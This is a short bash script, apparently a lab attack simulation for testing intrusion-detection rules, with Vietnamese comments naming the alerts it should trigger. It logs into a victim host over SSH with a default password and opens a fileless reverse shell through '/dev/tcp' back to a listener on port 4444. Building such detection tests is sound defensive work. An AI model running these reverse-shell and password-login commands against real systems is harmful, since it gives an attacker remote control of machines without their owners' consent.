#!/bin/bash
# Reverse shell "fileless": victim mở bash -i nối ngược về attacker, không ghi file ra đĩa.
# -> rule "Reverse shell ..." (critical) + luật C2 cổng nghi ngờ.
source "$(dirname "$0")/common.sh"
PASS="${VICTIM_PASSWORD:-Summer2026!}"
ATK="$(python3 -c 'import socket;print(socket.gethostbyname(socket.gethostname()))' 2>/dev/null)"
PORT=4444
banner "Reverse shell fileless -> gọi về ${ATK}:${PORT}"
# Listener nhận NHIỀU kết nối và giữ mở, để các lần victim nối lại đều sống -> revshell-watch (~10s) bắt được.
nohup python3 -c "
import socket,time
s=socket.socket(); s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
s.bind(('0.0.0.0',${PORT})); s.listen(5); s.settimeout(40)
cs=[]; end=time.time()+40
while time.time()<end:
    try: c,_=s.accept(); cs.append(c)
    except Exception: break
" >/tmp/revsh.log 2>&1 &
sleep 1
# victim nối lại nhiều lần trong phiên SSH (foreground victim), nền hoá cả ssh phía attacker.
( sshpass -p "$PASS" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    "victim@$TARGET" "for i in \$(seq 1 15); do bash -i >& /dev/tcp/${ATK}/${PORT} 0>&1; sleep 1; done" >/dev/null 2>&1 ) &
echo "reverse shell đã mở"
sleep 30
